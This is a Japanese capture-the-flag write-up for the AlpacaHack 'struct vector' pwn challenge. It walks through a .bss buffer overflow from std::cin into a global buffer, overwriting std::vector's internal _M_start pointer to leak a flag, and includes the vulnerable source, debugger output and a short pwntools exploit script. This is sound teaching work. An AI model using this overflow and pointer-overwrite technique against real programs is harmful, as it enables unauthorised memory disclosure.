---
title: 'Daily-AlpacaHack 「c++ pwn: struct vector」Hard Writeup'
description: .bss 上のBOFと，std::vector の内部ポインタ書き換えによるAARを組み合わせたPwn問題
date: 2026-12-15 20:50:00 +0900
categories: [CyberSecurity, CTF]
tags: [alpacahack, pwn, cpp]
---

# daily_alpaca-pwn-hard-cpp_pwn_struct_vector

## Summary

本問は，C++17でコンパイルされたバイナリの `std::cin >> buf` による **`.bss` 上のバッファオーバーフロー** と，**`std::vector` の内部ポインタ書き換え** を組み合わせたPwn問題です．  
グローバル変数 `buf[0x10]` の直後に `std::vector<char> v` の本体が配置されているため，オーバーフローで `v` の先頭メンバ `_M_start` (= `v.data()` の戻り値) を `flag[]` のアドレスに書き換られます．  
すると直後の `std::cout << v.data()` がAARとなり，`fgets()` で読み込まれたフラグが出力されます．

> - **Category**: Pwn
> - **Description**: 抽象化された世界へようこそ!
> - **Tools & TechStack**:
>   - Cpp
>   - Pwntools
>   - Pwndbg
> - **Release**: 2026/12/08
{: .prompt-info }

**配布ファイル**

```
.
├── chal
├── chal.cpp
├── compose.yml
├── Dockerfile
└── flag.txt

1 directory, 5 files
```

**バイナリ保護機構**

```shell
$ file ./chal
./chal: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=e6226b6a2d56faf8610a56ceec1d2b111da93fc5, for GNU/Linux 3.2.0, not stripped

$ checksec --file=chal
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

---

## ソースコードを読む

`chal.cpp`

```cpp
// g++ chal.cpp -o chal -no-pie -std=c++17
#include <cstdio>
#include <cstdlib>
#include <vector>
#include <iostream>

char buf[0x10];
std::vector<char> v = {'g','o','a','t'};
char flag[0x40];

int main(void) {
    FILE *f = fopen("flag.txt", "r");
    if (!f || !fgets(flag, sizeof(flag), f)) {
        std::cout << "open flag.txt failed. please open a ticket";
        exit(1);
    }

    std::cin >> buf;
    std::cout << v.data() << '\n';
}

__attribute__((constructor))
void setup() {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
}
```

18行目で標準入力から `buf[0x10]` に `std::cin` で直接値を読み込んでいるため，`buf[0x10]` にBoF脆弱性があります．

## **libstdc++** の実装を読む

### 1. `std::vector`

`stl_vector.h`

```cpp
//...
struct _Vector_impl_data
{
    pointer _M_start;
    pointer _M_finish;
    pointer _M_end_of_storage;
//...
}
```

**libstdc++**[^1] の実装を見ると，`std::vector` には3つのポインタを保持していることが分かります．  
`_M_start` は `<char>` への配列バッファの先頭 (ヒープ上に確保された要素配列の先頭) を持ち，`v.data()` もこのアドレスを返します．

そのため，`_M_start` を `buf[]` のBoFで書き換えることができれば，任意のアドレス先頭から `\0` までを `std::cout << v.data() << '\n'` で読みだすことができるはずです．

## エクスプロイトの作成・実行

### ペイロードに必要なアドレスを求める

必要な情報を以下に整理します．
また，`chal` バイナリは **No PIE (0x400000)** なため，ローカルで探したアドレスをそのまま転用できます．

```shell
pwndbg> p &buf
$1 = (<data variable, no debug info> *) 0x404340 <buf>

pwndbg> p &v
$2 = (<data variable, no debug info> *) 0x404350 <v>

pwndbg> p &flag
$3 = (<data variable, no debug info> *) 0x404380 <flag>
```

- **`&flag` の先頭アドレス:** `0x404380`
- **`buf` の先頭アドレス:** `0x404340`
- **`&v` の先頭アドレス:** `0x404350`
- **`buf[]` から `v` の `_M_start` までのオフセット**: `v - buf = 0x404350 - 0x404340 = 0x10 = 16`

### エクスプロイトの実装

```python
from pwn import *

elf = ELF("chal", checksec=False)

p = remote("localhost", 1337)

OFFSET = 16
FLAG_ADDR = elf.sym.get("flag", 0x404380)
log.info(f"FLAG_ADDR: {hex(FLAG_ADDR)}")
PAYLOAD = b"a" * OFFSET + p64(FLAG_ADDR)

p.sendline(PAYLOAD)

line = p.recvline(timeout=3)
print(line.decode(errors="replace"))
```

**実行結果**

```shell
$ python3 chal.py
[*] FLAG_ADDR: 0x404380
Alpaca{REDACTED}
```

---

## References

[^1]: [libstdc++: stl_vector.h Source File](https://gcc.gnu.org/onlinedocs/gcc-12.2.0/libstdc++/api/a00722_source.html)
